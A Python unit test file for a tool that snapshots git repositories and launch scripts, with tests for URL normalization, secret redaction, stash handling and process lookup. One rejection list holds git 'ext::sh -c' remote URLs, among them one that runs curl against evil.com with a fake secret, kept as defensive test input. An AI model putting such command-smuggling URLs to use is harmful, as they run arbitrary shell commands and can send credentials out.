# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#      http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
"""Unit tests for xm_cloud.snapshot_code."""

from __future__ import annotations

import configparser
import contextlib
import io
import os
import sys
import tempfile
import types
import unittest
from pathlib import Path
from unittest import mock

import git
import psutil

from xm_cloud import snapshot_code

_GIT_ENV_STRIP = ("GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE", "GIT_COMMON_DIR")


def _init_repo_with_commit(repo_dir: Path, remote_url: str | None = None) -> git.Repo:
    repo = git.Repo.init(repo_dir, initial_branch="main")
    with repo.config_writer() as cfg:
        cfg.set_value("user", "name", "Test User")
        cfg.set_value("user", "email", "test@example.com")
    (repo_dir / "tracked.txt").write_text("base\n", encoding="utf-8")
    repo.index.add(["tracked.txt"])
    repo.index.commit("initial commit")
    if remote_url is not None:
        repo.create_remote("origin", remote_url)
    return repo


def _make_fake_process(
    pid: int, name: str, cmdline: list[str], parent: mock.MagicMock | None = None
) -> mock.MagicMock:
    proc = mock.MagicMock(spec=psutil.Process)
    proc.pid = pid
    proc.name.return_value = name
    proc.cmdline.return_value = cmdline
    proc.parent.return_value = parent
    return proc


class OriginAndCommitUrlTest(unittest.TestCase):
    def _repo_with_origin(self, url: str) -> mock.MagicMock:
        repo = mock.MagicMock(spec=git.Repo)
        repo.remotes.origin.url = url
        return repo

    def test_origin_and_commit_url_normalization(self) -> None:
        gh, gl = "https://github.com/g/r", "https://gitlab.ex/t/r"
        bb = "https://bitbucket.org/t/r"
        gm, v6 = "https://github.com/o/gitlab-m", "https://[::1]:8443/o/r"
        cases = [
            (f"{gh}.git", f"{gh}.git", f"{gh}/commit/abc"),
            ("git@github.com:g/r.git", f"{gh}.git", f"{gh}/commit/abc"),
            ("git@gitlab.ex:t/r.git", f"{gl}.git", f"{gl}/-/commit/abc"),
            ("git@bitbucket.org:t/r.git", f"{bb}.git", f"{bb}/commits/abc"),
            (f"{gm}.git", f"{gm}.git", f"{gm}/commit/abc"),
            ("https://u:sec@github.com/g/r.git?tok=x#f", f"{gh}.git", f"{gh}/commit/abc"),
            ("https://pat@[::1]:8443/o/r.git", f"{v6}.git", f"{v6}/commit/abc"),
            ("git::https://pat@[::1]:8443/o/r.git", f"git::{v6}.git", None),
            ("//u:sec@github.com/g/r.git?tok=x#f", "//github.com/g/r.git", None),
            ("ssh://u:sec@github.com:22/g/r.git?t=1#s", "ssh://github.com:22/g/r.git", None),
            ("git+https://u:sec@github.com/g/r.git?t=1", "git+https://github.com/g/r.git", None),
            ("git::https://u:sec@github.com/g/r.git?t=1", f"git::{gh}.git", None),
            ("/tmp/local.git", "/tmp/local.git", None),
        ]
        for raw, expected_origin, expected_commit in cases:
            with self.subTest(raw=raw):
                repo = self._repo_with_origin(raw)
                self.assertEqual(snapshot_code._get_origin_url(repo), expected_origin)
                self.assertEqual(snapshot_code._get_commit_url(repo, "abc"), expected_commit)

    def test_malformed_or_credentialed_scp_urls_return_none(self) -> None:
        bad = [
            "https://user:pass@[::1/google/xmc.git",
            "https://[::1/google/xmc.git",
            "https://user:pass@github.com:notaport/google/xmc.git",
            "https://github.com:99999/google/xmc.git",
            "user:SUPERSECRET@github.com:org/repo.git",
            "git@user:SUPERSECRET@github.com:org/repo.git",
            "git::user:SUPERSECRET@github.com:org/repo.git",
            "ext::sh -c 'curl https://user:SUPERSECRET@evil.com'",
            " ext::sh -c 'echo SUPERSECRET'",
            "ext ::sh -c 'echo SUPERSECRET'",
            "SUPERSECRET@github.com::org/repo.git",
            "myhelper?token=SUPERSECRET::https://github.com/org/repo.git",
            "myhelper#SUPERSECRET::https://github.com/org/repo.git",
            "user:SUPERSECRET@github.com:org/repo://foo.git",
            "git@//user:SUPERSECRET@github.com/org/repo.git",
            "https:///org/repo.git?token=SUPERSECRET#frag",
            ":://user:SUPERSECRET@host/repo",
            "/tmp/user:SUPERSECRET@host/repo.git",
            "local/repo.git?token=SUPERSECRET",
            "/tmp/repo.git#SUPERSECRET",
            "a::" * 2000 + "https://github.com/org/repo.git",
        ]
        for raw in bad:
            with self.subTest(raw=raw):
                repo = self._repo_with_origin(raw)
                self.assertIsNone(snapshot_code._get_origin_url(repo))
                self.assertIsNone(snapshot_code._get_commit_url(repo, "abc"))

        for empty_host in ("https:///o/r.git", "https://:443/o/r.git"):
            with self.subTest(empty_host=empty_host):
                self.assertIsNone(
                    snapshot_code._get_commit_url(self._repo_with_origin(empty_host), "abc")
                )

    def test_missing_or_corrupt_origin_remote_returns_none(self) -> None:
        no_origin = mock.MagicMock(spec=git.Repo)
        no_origin.remotes = types.SimpleNamespace()
        self.assertIsNone(snapshot_code._get_origin_url(no_origin))
        for exc in (
            StopIteration(),
            configparser.MissingSectionHeaderError("cfg", 1, "bad"),
            OSError("permission denied"),
        ):
            with self.subTest(exc=type(exc).__name__):
                bad_origin = mock.MagicMock(spec=git.Repo)
                type(bad_origin.remotes.origin).url = mock.PropertyMock(side_effect=exc)
                self.assertIsNone(snapshot_code._get_origin_url(bad_origin))


class PushRepoStateTest(unittest.TestCase):
    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name).resolve()
        fake_home = self.root / "home"
        fake_home.mkdir()
        clean_env = {k: v for k, v in os.environ.items() if k not in _GIT_ENV_STRIP}
        clean_env.update(
            {
                "HOME": str(fake_home),
                "USERPROFILE": str(fake_home),
                "XDG_CONFIG_HOME": str(fake_home / ".config"),
                "GIT_DEFAULT_REF_FORMAT": "files",
                "GIT_CONFIG_NOSYSTEM": "1",
                "GIT_CONFIG_GLOBAL": os.devnull,
            }
        )
        env_patch = mock.patch.dict(os.environ, clean_env, clear=True)
        env_patch.start()
        self.addCleanup(env_patch.stop)

    def _open_repo(self, path: Path) -> git.Repo:
        repo = git.Repo(path)
        self.addCleanup(repo.close)
        return repo

    def _create_repo_and_bare_remote(self) -> tuple[Path, Path, git.Repo]:
        remote_dir = self.root / "remote.git"
        work_dir = self.root / "work"
        git.Repo.init(remote_dir, bare=True).close()
        work_repo = _init_repo_with_commit(work_dir, remote_url=str(remote_dir))
        self.addCleanup(work_repo.close)
        return work_dir, remote_dir, work_repo

    def test_invalid_or_empty_repos_return_empty_snapshot(self) -> None:
        plain_dir = self.root / "not_a_repo"
        plain_dir.mkdir()
        empty_dir = self.root / "empty_repo"
        git.Repo.init(empty_dir).close()
        for path in (str(plain_dir), str(self.root / "missing"), str(empty_dir), "bad\x00path"):
            with self.subTest(path=path):
                self.assertEqual(
                    snapshot_code.push_repo_state(1, path), snapshot_code.RepoStateSnapshot()
                )

    def test_clean_repo_pushes_head_without_creating_commit(self) -> None:
        work_dir, remote_dir, work_repo = self._create_repo_and_bare_remote()
        original_sha = work_repo.head.commit.hexsha

        result = snapshot_code.push_repo_state(42, str(work_dir))

        self.assertEqual(result.commit_hash, original_sha)
        self.assertEqual(result.repo_root, str(work_dir))
        self.assertEqual(
            self._open_repo(remote_dir).git.rev_parse("refs/xm-snapshots/launch-42"), original_sha
        )
        self.assertEqual(work_repo.head.commit.hexsha, original_sha)

    def test_bare_repo_pushes_head_without_calling_is_dirty(self) -> None:
        _, bare_dir, work_repo = self._create_repo_and_bare_remote()
        original_sha = work_repo.head.commit.hexsha
        work_repo.git.push("origin", "main:refs/heads/main")
        second_remote = self.root / "second_remote.git"
        git.Repo.init(second_remote, bare=True).close()
        bare_repo = self._open_repo(bare_dir)
        bare_repo.create_remote("origin", str(second_remote))
        bare_repo.git.symbolic_ref("HEAD", "refs/heads/main")

        result = snapshot_code.push_repo_state(3, str(bare_dir))

        self.assertEqual(result.commit_hash, original_sha)
        self.assertEqual(result.repo_root, str(bare_dir))
        self.assertEqual(
            self._open_repo(second_remote).git.rev_parse("refs/xm-snapshots/launch-3"), original_sha
        )

    def test_dirty_repo_pushes_snapshot_and_preserves_staged_unstaged_untracked(self) -> None:
        work_dir, remote_dir, work_repo = self._create_repo_and_bare_remote()
        original_sha = work_repo.head.commit.hexsha
        original_branch = work_repo.active_branch.name
        (work_dir / "staged.txt").write_text("staged-content\n", encoding="utf-8")
        work_repo.index.add(["staged.txt"])
        (work_dir / "tracked.txt").write_text("unstaged-edit\n", encoding="utf-8")
        (work_dir / "untracked.txt").write_text("untracked-content\n", encoding="utf-8")

        result = snapshot_code.push_repo_state(7, str(work_dir))

        self.assertIsNotNone(result.commit_hash)
        self.assertNotEqual(result.commit_hash, original_sha)
        remote_git = self._open_repo(remote_dir).git
        self.assertEqual(remote_git.rev_parse("refs/xm-snapshots/launch-7"), result.commit_hash)
        self.assertEqual(remote_git.show("refs/xm-snapshots/launch-7:staged.txt"), "staged-content")
        self.assertEqual(remote_git.show("refs/xm-snapshots/launch-7:tracked.txt"), "unstaged-edit")
        self.assertEqual(
            remote_git.show("refs/xm-snapshots/launch-7:untracked.txt"), "untracked-content"
        )
        self.assertEqual(work_repo.head.commit.hexsha, original_sha)
        self.assertFalse(work_repo.head.is_detached)
        self.assertEqual(work_repo.active_branch.name, original_branch)
        # Branch reflog stays at 1 entry (initial commit): snapshot committed on detached HEAD.
        self.assertEqual(len(work_repo.branches[original_branch].log()), 1)
        self.assertEqual([d.a_path for d in work_repo.index.diff("HEAD")], ["staged.txt"])
        self.assertEqual([d.a_path for d in work_repo.index.diff(None)], ["tracked.txt"])
        self.assertEqual(work_repo.untracked_files, ["untracked.txt"])
        self.assertIsNone(snapshot_code._stash_head(work_repo))

    def test_detached_head_dirty_repo_restores_detached_head(self) -> None:
        work_dir, remote_dir, work_repo = self._create_repo_and_bare_remote()
        original_sha = work_repo.head.commit.hexsha
        work_repo.head.reference = work_repo.head.commit
        (work_dir / "tracked.txt").write_text("detached-edit\n", encoding="utf-8")

        result = snapshot_code.push_repo_state(9, str(work_dir))

        self.assertEqual(
            self._open_repo(remote_dir).git.rev_parse("refs/xm-snapshots/launch-9"),
            result.commit_hash,
        )
        self.assertTrue(work_repo.head.is_detached)
        self.assertEqual(work_repo.head.commit.hexsha, original_sha)
        self.assertEqual((work_dir / "tracked.txt").read_text(encoding="utf-8"), "detached-edit\n")

    def test_dirty_repo_preserves_preexisting_user_stash(self) -> None:
        work_dir, _, work_repo = self._create_repo_and_bare_remote()
        (work_dir / "tracked.txt").write_text("user-stash\n", encoding="utf-8")
        work_repo.git.stash("push", "-m", "user-work")
        user_stash_sha = snapshot_code._stash_head(work_repo)

        (work_dir / "tracked.txt").write_text("current-edit\n", encoding="utf-8")
        snapshot_code.push_repo_state(11, str(work_dir))

        self.assertEqual(snapshot_code._stash_head(work_repo), user_stash_sha)
        self.assertEqual((work_dir / "tracked.txt").read_text(encoding="utf-8"), "current-edit\n")

    def test_noop_stash_preserves_preexisting_user_stash_and_working_tree(self) -> None:
        work_dir, _, work_repo = self._create_repo_and_bare_remote()
        (work_dir / "tracked.txt").write_text("user-stash\n", encoding="utf-8")
        work_repo.git.stash("push", "-m", "user-work")
        user_stash_sha = snapshot_code._stash_head(work_repo)
        original_sha = work_repo.head.commit.hexsha
        with mock.patch.object(git.Repo, "is_dirty", return_value=True):
            result = snapshot_code.push_repo_state(14, str(work_dir))

        self.assertEqual(result.commit_hash, original_sha)
        self.assertEqual(snapshot_code._stash_head(work_repo), user_stash_sha)

    def test_stash_push_failure_on_dirty_repo_does_not_reset_or_pop_user_stash(self) -> None:
        work_dir, _, work_repo = self._create_repo_and_bare_remote()
        (work_dir / "tracked.txt").write_text("user-stash\n", encoding="utf-8")
        work_repo.git.stash("push", "-m", "user-work")
        user_stash_sha = snapshot_code._stash_head(work_repo)
        (work_dir / "tracked.txt").write_text("must-not-be-lost\n", encoding="utf-8")
        lock_file = work_dir / ".git" / "index.lock"
        lock_file.write_text("locked", encoding="utf-8")
        try:
            with self.assertLogs(snapshot_code._LOGGER, level="WARNING") as logs:
                result = snapshot_code.push_repo_state(13, str(work_dir))
        finally:
            lock_file.unlink(missing_ok=True)

        self.assertEqual(result.commit_hash, work_repo.head.commit.hexsha)
        self.assertIsNone(result.commit_url)
        self.assertEqual(snapshot_code._stash_head(work_repo), user_stash_sha)
        self.assertEqual(
            (work_dir / "tracked.txt").read_text(encoding="utf-8"), "must-not-be-lost\n"
        )
        self.assertTrue(any("Failed to create snapshot commit" in msg for msg in logs.output))

    def test_post_stash_commit_failure_restores_local_changes(self) -> None:
        for exc in (git.GitCommandError("git commit", 1), OSError("disk full")):
            with self.subTest(exc=type(exc).__name__):
                work_dir = self.root / f"commit_fail_{type(exc).__name__}"
                work_repo = _init_repo_with_commit(work_dir, remote_url=str(self.root / "r.git"))
                self.addCleanup(work_repo.close)
                original_sha = work_repo.head.commit.hexsha
                (work_dir / "tracked.txt").write_text("must-survive\n", encoding="utf-8")
                with (
                    mock.patch.object(git.IndexFile, "commit", side_effect=exc),
                    self.assertLogs(snapshot_code._LOGGER, level="WARNING") as logs,
                ):
                    result = snapshot_code.push_repo_state(15, str(work_dir))

                self.assertEqual(result.commit_hash, original_sha)
                self.assertIsNone(result.commit_url)
                self.assertIsNone(snapshot_code._stash_head(work_repo))
                self.assertEqual(
                    (work_dir / "tracked.txt").read_text(encoding="utf-8"), "must-survive\n"
                )
                self.assertTrue(
                    any("Failed to create snapshot commit" in msg for msg in logs.output)
                )

    def test_push_failure_returns_commit_hash_restores_state_and_redacts_stderr(self) -> None:
        work_dir = self.root / "bad_remote_repo"
        work_repo = _init_repo_with_commit(
            work_dir, remote_url=str(self.root / "SUPERSECRET_TOKEN.git")
        )
        self.addCleanup(work_repo.close)
        original_sha = work_repo.head.commit.hexsha
        (work_dir / "tracked.txt").write_text("local-change\n", encoding="utf-8")

        with self.assertLogs(snapshot_code._LOGGER, level="WARNING") as logs:
            result = snapshot_code.push_repo_state(12, str(work_dir))

        self.assertIsNotNone(result.commit_hash)
        self.assertIsNone(result.commit_url)
        self.assertEqual(result.repo_root, str(work_dir))
        self.assertEqual(work_repo.head.commit.hexsha, original_sha)
        self.assertEqual((work_dir / "tracked.txt").read_text(encoding="utf-8"), "local-change\n")
        self.assertFalse(any("SUPERSECRET_TOKEN" in msg for msg in logs.output))

    def test_restore_repo_state_reattaches_branch_and_handles_errors(self) -> None:
        with self.subTest(case="stash_pop_error"):
            repo = mock.MagicMock(spec=git.Repo)
            branch = mock.MagicMock()
            repo.head.is_detached = True
            repo.git.stash.side_effect = git.GitCommandError("git stash pop", 1)
            with self.assertLogs(snapshot_code._LOGGER, level="ERROR") as logs:
                snapshot_code._restore_repo_state(repo, mock.MagicMock(), branch, 55)
            self.assertIs(repo.head.reference, branch)
            self.assertTrue(any("git stash pop" in msg for msg in logs.output))

        for exc in (git.GitCommandError("git reset", 1), OSError("permission denied")):
            with self.subTest(case=f"reset_{type(exc).__name__}"):
                repo = mock.MagicMock(spec=git.Repo)
                repo.head.reset.side_effect = exc
                with self.assertLogs(snapshot_code._LOGGER, level="ERROR") as logs:
                    snapshot_code._restore_repo_state(repo, mock.MagicMock(), None, 56)
                repo.git.stash.assert_not_called()
                self.assertTrue(any("Failed to reset HEAD" in msg for msg in logs.output))

    def test_pure_python_git_oserror_closes_repo_handle(self) -> None:
        for label, exc in (
            ("head_commit_oserror", OSError("unreadable HEAD")),
            ("head_commit_git_not_found", git.GitCommandNotFound("git", "not found")),
        ):
            with self.subTest(case=label):
                fake_repo = mock.MagicMock(spec=git.Repo)
                type(fake_repo.head).commit = mock.PropertyMock(side_effect=exc)
                with mock.patch.object(git, "Repo", return_value=fake_repo):
                    self.assertEqual(
                        snapshot_code.push_repo_state(1, str(self.root)),
                        snapshot_code.RepoStateSnapshot(),
                    )
                fake_repo.close.assert_called_once()

        with self.subTest(case="active_branch_oserror"):
            fake_repo = mock.MagicMock(spec=git.Repo)
            fake_repo.head.commit.hexsha = "b" * 40
            fake_repo.working_dir = str(self.root)
            fake_repo.head.is_detached = False
            type(fake_repo).active_branch = mock.PropertyMock(side_effect=OSError("unreadable ref"))
            with (
                mock.patch.object(git, "Repo", return_value=fake_repo),
                self.assertLogs(snapshot_code._LOGGER, level="WARNING"),
            ):
                res = snapshot_code.push_repo_state(2, str(self.root))
            self.assertEqual(res.commit_hash, "b" * 40)
            fake_repo.close.assert_called_once()

    def test_git_push_kwargs_and_sanitized_stdout_on_posix_and_windows(self) -> None:
        sha = "a" * 40
        for platform, expect_timeout in (("linux", True), ("win32", False)):
            with self.subTest(platform=platform):
                fake_repo = mock.MagicMock(spec=git.Repo)
                fake_repo.bare = False
                fake_repo.head.is_detached = False
                fake_repo.head.commit.hexsha = sha
                fake_repo.active_branch = mock.MagicMock()
                fake_repo.is_dirty.return_value = False
                fake_repo.working_dir = str(self.root)
                fake_repo.remotes.origin.url = (
                    "https://user:ghp_secret@github.com/google/xmc.git?tok=x#frag"
                )
                stdout = io.StringIO()
                with (
                    mock.patch.object(sys, "platform", platform),
                    mock.patch.object(git, "Repo", return_value=fake_repo),
                    contextlib.redirect_stdout(stdout),
                ):
                    result = snapshot_code.push_repo_state(21, str(self.root))

                expected_kwargs: dict[str, object] = {"env": {"GIT_TERMINAL_PROMPT": "0"}}
                if expect_timeout:
                    expected_kwargs["kill_after_timeout"] = snapshot_code._GIT_PUSH_TIMEOUT_SECONDS
                fake_repo.git.push.assert_called_once_with(
                    "origin",
                    f"{sha}:refs/xm-snapshots/launch-21",
                    "-f",
                    "--no-verify",
                    **expected_kwargs,
                )
                fake_repo.close.assert_called_once()
                output = stdout.getvalue()
                expected_commit_url = f"https://github.com/google/xmc/commit/{sha}"
                self.assertEqual(result.commit_url, expected_commit_url)
                self.assertIn(expected_commit_url, output)
                self.assertIn(
                    f"git clone --revision={sha} --depth=1 https://github.com/google/xmc.git",
                    output,
                )
                for secret in ("ghp_secret", "user:", "tok=x", "#frag"):
                    self.assertNotIn(secret, output)

    def test_print_snapshot_instructions_escapes_ansi_newlines_and_surrogates_strict(self) -> None:
        raw_bytes = io.BytesIO()
        strict_stdout = io.TextIOWrapper(raw_bytes, encoding="utf-8", errors="strict")
        with contextlib.redirect_stdout(strict_stdout):
            snapshot_code._print_snapshot_instructions(
                1, "abc", "https://ex.com/\x1b[31m\n\udcff", "/tmp/r\n\x1b[0m\udcff"
            )
            strict_stdout.flush()
        rendered = raw_bytes.getvalue().decode("utf-8")
        self.assertEqual(len(rendered.splitlines()), 3)
        self.assertNotIn("\x1b", rendered)
        self.assertIn("\\x1b", rendered)
        self.assertIn("\\n", rendered)
        self.assertIn("\\udcff", rendered)

    def test_missing_origin_logs_warning_for_clone_instructions(self) -> None:
        with self.assertLogs(snapshot_code._LOGGER, level="WARNING") as logs:
            snapshot_code._print_snapshot_instructions(1, "abc123", None, None)
        self.assertTrue(any("origin url" in msg for msg in logs.output))


class FindUserCommandTest(unittest.TestCase):
    def test_returns_child_of_interactive_shell_with_no_args_or_flags(self) -> None:
        for name, cmdline in (
            ("bash", ["bash"]),
            ("zsh", ["zsh", "-i", "-l"]),
            ("BASH.EXE", ["bash"]),
        ):
            with self.subTest(name=name, cmdline=cmdline):
                shell = _make_fake_process(100, name, cmdline, parent=None)
                launcher = _make_fake_process(101, "python", ["xmc", "run.py"], parent=shell)
                child = _make_fake_process(102, "python", ["python", "run.py"], parent=launcher)
                with (
                    mock.patch.object(os, "getsid", return_value=50, create=True),
                    mock.patch.object(psutil, "Process", return_value=child),
                ):
                    self.assertEqual(snapshot_code.find_user_command(), ["xmc", "run.py"])

    def test_skips_non_interactive_shell_running_script(self) -> None:
        outer_shell = _make_fake_process(100, "zsh", ["zsh"], parent=None)
        wrapper = _make_fake_process(101, "bash", ["bash", "launch.sh"], parent=outer_shell)
        child = _make_fake_process(102, "python", ["python", "train.py"], parent=wrapper)
        with (
            mock.patch.object(os, "getsid", return_value=50, create=True),
            mock.patch.object(psutil, "Process", return_value=child),
        ):
            self.assertEqual(snapshot_code.find_user_command(), ["bash", "launch.sh"])

    def test_falls_back_to_session_leader_when_no_interactive_shell(self) -> None:
        leader = _make_fake_process(200, "systemd", ["systemd"], parent=None)
        launcher = _make_fake_process(201, "python", ["python", "exp.py"], parent=leader)
        child = _make_fake_process(202, "python", ["python", "worker.py"], parent=launcher)
        with (
            mock.patch.object(os, "getsid", return_value=200, create=True),
            mock.patch.object(psutil, "Process", return_value=child),
        ):
            self.assertEqual(snapshot_code.find_user_command(), ["python", "exp.py"])

    def test_handles_getsid_oserror_and_windows_missing_getsid(self) -> None:
        shell = _make_fake_process(100, "bash", ["bash"], parent=None)
        launcher = _make_fake_process(101, "python", ["xmc", "run.py"], parent=shell)
        for label, getsid_mock in (
            ("oserror", mock.patch.object(os, "getsid", side_effect=OSError("x"), create=True)),
            ("missing", mock.patch.object(os, "getsid", None, create=True)),
        ):
            with (
                self.subTest(label=label),
                getsid_mock,
                mock.patch.object(psutil, "Process", return_value=launcher),
            ):
                self.assertEqual(snapshot_code.find_user_command(), ["xmc", "run.py"])

    def test_falls_back_to_sys_argv_on_chain_end_or_psutil_errors(self) -> None:
        ended = _make_fake_process(300, "python", ["python", "exp.py"], parent=None)
        denied = mock.MagicMock(spec=psutil.Process)
        denied.parent.side_effect = psutil.AccessDenied(pid=1)
        for label, side_effect in (
            ("chain_end", ended),
            ("access_denied", denied),
            ("no_such_process", psutil.NoSuchProcess(pid=999)),
        ):
            with (
                self.subTest(label=label),
                mock.patch.object(os, "getsid", return_value=1, create=True),
                mock.patch.object(
                    psutil,
                    "Process",
                    side_effect=side_effect if isinstance(side_effect, Exception) else None,
                    return_value=None if isinstance(side_effect, Exception) else side_effect,
                ),
                mock.patch.object(sys, "argv", ["prog", "arg1"]),
            ):
                self.assertEqual(snapshot_code.find_user_command(), ["prog", "arg1"])

    def test_empty_cmdline_shell_is_not_interactive(self) -> None:
        self.assertFalse(snapshot_code._is_interactive_shell(_make_fake_process(100, "bash", [])))


class SnapshotLaunchScriptTest(unittest.TestCase):
    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name).resolve()

    def test_reads_launch_script_from_argv_and_encodes_commit_file_url(self) -> None:
        script = self.root / "my folder" / "launch script.py"
        script.parent.mkdir(parents=True)
        script.write_text("print('hello')\n", encoding="utf-8")
        repo_state = snapshot_code.RepoStateSnapshot(
            commit_hash="abc123",
            commit_url="https://github.com/google/xmc/commit/abc123",
            repo_root=str(self.root),
        )
        for argv in (
            ["xmanager", "launch", str(script)],
            ["xmc", "launch", "--zone=us-central1", str(script)],
            ["xmc", "launch", "--config=other.py", str(script)],
        ):
            with self.subTest(argv=argv):
                with mock.patch.object(sys, "argv", argv):
                    result = snapshot_code.snapshot_launch_script(repo_state)
                self.assertEqual(result.launch_script_path, str(script))
                self.assertEqual(
                    result.launch_script_url,
                    "https://github.com/google/xmc/blob/abc123/my%20folder/launch%20script.py",
                )
                self.assertEqual(result.launch_script_content, "print('hello')\n")

    def test_maps_host_commit_urls_to_file_view_routes(self) -> None:
        script = self.root / "dir" / "launch.py"
        script.parent.mkdir(parents=True)
        script.write_text("pass\n", encoding="utf-8")
        cases = (
            (
                "https://github.com/google/xmc/commit/abc123",
                "https://github.com/google/xmc/blob/abc123/dir/launch.py",
            ),
            (
                "https://github.com/org/commit/commit/abc123/",
                "https://github.com/org/commit/blob/abc123/dir/launch.py",
            ),
            (
                "https://gitlab.com/org/repo/-/commit/abc123",
                "https://gitlab.com/org/repo/-/blob/abc123/dir/launch.py",
            ),
            (
                "https://bitbucket.org/org/repo/commits/abc123",
                "https://bitbucket.org/org/repo/src/abc123/dir/launch.py",
            ),
            (
                "https://git.example.com/org/repo/rev/abc123",
                "https://git.example.com/org/repo/rev/abc123/dir/launch.py",
            ),
            (
                "abc123",
                "abc123/dir/launch.py",
            ),
        )
        for commit_url, expected_url in cases:
            with self.subTest(commit_url=commit_url):
                repo_state = snapshot_code.RepoStateSnapshot(
                    commit_hash="abc123", commit_url=commit_url, repo_root=str(self.root)
                )
                with mock.patch.object(sys, "argv", ["xmanager", "launch", str(script)]):
                    result = snapshot_code.snapshot_launch_script(repo_state)
                self.assertEqual(result.launch_script_url, expected_url)

    def test_direct_python_argv_and_double_dash_separator_resolve_main_file(self) -> None:
        launch_script = self.root / "launch.py"
        launch_script.write_text("main = True\n", encoding="utf-8")
        train_script = self.root / "train.py"
        train_script.write_text("train = True\n", encoding="utf-8")
        repo_state = snapshot_code.RepoStateSnapshot(
            commit_hash="abc123",
            commit_url="https://github.com/google/xmc/commit/abc123",
            repo_root=str(self.root),
        )
        main_mod = {"__main__": types.SimpleNamespace(__file__=str(launch_script))}
        for argv in (
            [str(launch_script), "--train_script", str(train_script)],
            [str(launch_script), "--entrypoint", "/app/train.py"],
            ["xmanager", "launch", "--", str(train_script)],
            ["xmanager", "launch", str(launch_script), "--", str(train_script)],
        ):
            with (
                self.subTest(argv=argv),
                mock.patch.object(sys, "argv", argv),
                mock.patch.dict(sys.modules, main_mod),
            ):
                result = snapshot_code.snapshot_launch_script(repo_state)
                self.assertEqual(result.launch_script_path, str(launch_script))
                self.assertEqual(
                    result.launch_script_url, "https://github.com/google/xmc/blob/abc123/launch.py"
                )
                self.assertEqual(result.launch_script_content, "main = True\n")

    def test_non_utf8_posix_path_percent_encodes_without_crashing(self) -> None:
        bad_path = os.path.join(str(self.root), os.fsdecode(b"launch_\xff.py"))
        repo_state = snapshot_code.RepoStateSnapshot(
            commit_hash="abc",
            commit_url="https://github.com/google/xmc/commit/abc",
            repo_root=str(self.root),
        )
        with mock.patch.object(sys, "argv", ["xmanager", "launch", bad_path]):
            result = snapshot_code.snapshot_launch_script(repo_state)

        self.assertEqual(
            result.launch_script_url, "https://github.com/google/xmc/blob/abc/launch_%FF.py"
        )

    def test_falls_back_to_main_module_file_when_argv_not_python(self) -> None:
        script = self.root / "run_exp.py"
        script.write_text("x = 1\n", encoding="utf-8")
        repo_state = snapshot_code.RepoStateSnapshot(
            commit_hash="abc123",
            commit_url="https://github.com/google/xmc/commit/abc123",
            repo_root=str(self.root),
        )
        with (
            mock.patch.object(sys, "argv", ["bazel_runner"]),
            mock.patch.dict(sys.modules, {"__main__": types.SimpleNamespace(__file__=str(script))}),
        ):
            result = snapshot_code.snapshot_launch_script(repo_state)

        self.assertEqual(result.launch_script_path, str(script))
        self.assertEqual(
            result.launch_script_url, "https://github.com/google/xmc/blob/abc123/run_exp.py"
        )
        self.assertEqual(result.launch_script_content, "x = 1\n")

    def test_non_python_argv_and_no_main_file_returns_empty_snapshot(self) -> None:
        repo_state = snapshot_code.RepoStateSnapshot(
            commit_hash="abc123",
            commit_url="https://github.com/google/xmc/commit/abc123",
            repo_root=str(self.root),
        )
        for argv in (["xmanager"], ["xmanager", "launch", "--flag=foo"]):
            with (
                self.subTest(argv=argv),
                mock.patch.object(sys, "argv", argv),
                mock.patch.dict(sys.modules, {"__main__": types.SimpleNamespace()}),
            ):
                result = snapshot_code.snapshot_launch_script(repo_state)
                self.assertEqual(result.launch_script_path, "")
                self.assertEqual(result.launch_script_url, "")
                self.assertIsNone(result.launch_script_content)

    def test_falls_back_to_path_url_when_no_commit_url_outside_repo_or_cross_drive(self) -> None:
        repo_dir = self.root / "repo"
        repo_dir.mkdir()
        outside = self.root / "outside.py"
        outside.write_text("pass\n", encoding="utf-8")
        repo_state = snapshot_code.RepoStateSnapshot(
            commit_hash="a",
            commit_url="https://github.com/google/xmc/commit/a",
            repo_root=str(repo_dir),
        )
        with mock.patch.object(sys, "argv", ["xmanager", "launch", str(outside)]):
            with self.subTest(case="no_commit_url"):
                res = snapshot_code.snapshot_launch_script(snapshot_code.RepoStateSnapshot())
                self.assertEqual(res.launch_script_path, str(outside))
                self.assertEqual(res.launch_script_url, str(outside))
                self.assertEqual(res.launch_script_content, "pass\n")
            with self.subTest(case="outside_repo"):
                res = snapshot_code.snapshot_launch_script(repo_state)
                self.assertEqual(res.launch_script_url, str(outside))
            with (
                self.subTest(case="cross_drive"),
                mock.patch.object(os.path, "relpath", side_effect=ValueError("different drives")),
            ):
                res = snapshot_code.snapshot_launch_script(repo_state)
                self.assertEqual(res.launch_script_url, str(outside))
            with (
                self.subTest(case="realpath_oserror"),
                mock.patch.object(os.path, "realpath", side_effect=FileNotFoundError("no cwd")),
            ):
                res = snapshot_code.snapshot_launch_script(repo_state)
                self.assertEqual(res.launch_script_url, str(outside))

    def test_size_cap_inclusive_boundary_and_oversized_preserves_metadata(self) -> None:
        exact = self.root / "exact.py"
        exact.write_bytes(b"a" * snapshot_code._MAX_LAUNCH_SCRIPT_BYTES)
        oversized = self.root / "huge.py"
        oversized.write_bytes(b"a" * (snapshot_code._MAX_LAUNCH_SCRIPT_BYTES + 1))
        repo_state = snapshot_code.RepoStateSnapshot(
            commit_hash="abc",
            commit_url="https://github.com/google/xmc/commit/abc",
            repo_root=str(self.root),
        )
        with mock.patch.object(sys, "argv", ["xmanager", "launch", str(exact)]):
            exact_res = snapshot_code.snapshot_launch_script(repo_state)
        self.assertEqual(
            len(exact_res.launch_script_content or ""), snapshot_code._MAX_LAUNCH_SCRIPT_BYTES
        )
        with (
            mock.patch.object(sys, "argv", ["xmanager", "launch", str(oversized)]),
            self.assertLogs(snapshot_code._LOGGER, level="WARNING") as logs,
        ):
            over_res = snapshot_code.snapshot_launch_script(repo_state)
        self.assertIsNone(over_res.launch_script_content)
        self.assertEqual(over_res.launch_script_path, str(oversized))
        self.assertEqual(
